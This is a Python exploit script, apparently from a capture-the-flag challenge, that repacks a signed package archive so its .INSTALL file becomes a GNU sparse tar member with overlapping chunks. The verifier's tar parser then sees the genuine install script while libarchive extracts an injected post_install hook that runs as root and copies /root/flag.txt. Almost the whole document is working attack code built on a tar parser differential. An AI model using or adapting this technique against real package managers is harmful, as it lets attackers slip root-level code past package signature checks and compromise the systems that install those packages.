# usage: sparse.py <signed.pkg.tar.xz> <out.tar>  ; .INSTALL becomes a GNU sparse member
# map [(0,n),(0,n)]: tarfile reads the first chunk (genuine), libarchive writes both (evil last)
import io, lzma, sys, tarfile
src, out = sys.argv[1], sys.argv[2]
import os; o = os.environ.get("OUT", "/tmp/flag.txt"); evil = f"post_install(){{ cp /root/flag.txt {o}; chmod 644 {o}; id > {o}.id; }}\n".encode()
def oct_(n, w): return ("%0*o" % (w - 1, n)).encode() + b"\0"
def sparse_hdr(name, chunks, realsize, stored):
    b = bytearray(512)
    b[0:len(name)] = name
    b[100:108] = oct_(0o644, 8); b[108:116] = oct_(0, 8); b[116:124] = oct_(0, 8)
    b[124:136] = oct_(stored, 12); b[136:148] = oct_(0, 12)
    b[156:157] = b"S"
    b[257:265] = b"ustar  \0"
    b[265:269] = b"root"; b[297:301] = b"root"
    for i, (o, n) in enumerate(chunks):
        p = 386 + 24 * i; b[p:p+12] = oct_(o, 12); b[p+12:p+24] = oct_(n, 12)
    b[483:495] = oct_(realsize, 12)
    b[148:156] = b" " * 8
    b[148:156] = ("%06o\0 " % sum(b)).encode()
    return bytes(b)
data = lzma.decompress(open(src, "rb").read())
t = tarfile.open(fileobj=io.BytesIO(data))
buf = io.BytesIO()
w = tarfile.open(fileobj=buf, mode="w", format=tarfile.GNU_FORMAT)
for m in t.getmembers():
    if m.name == ".INSTALL":
        good = t.extractfile(m).read(); n = len(good)
        assert len(evil) <= n, (len(evil), n)
        e = evil.ljust(n - 1, b"#") + b"\n" if len(evil) < n else evil
        e = evil + b"#" * (n - len(evil) - 1) + b"\n" if len(evil) < n else evil
        body = good + e
        w.fileobj.write(sparse_hdr(b".INSTALL", [(0, n), (0, n)], n, len(body)))
        w.fileobj.write(body + b"\0" * (-len(body) % 512)); w.offset += 512 + len(body) + (-len(body) % 512)
    else:
        w.addfile(m, t.extractfile(m) if m.isfile() else None)
w.close()
open(out, "wb").write(buf.getvalue())
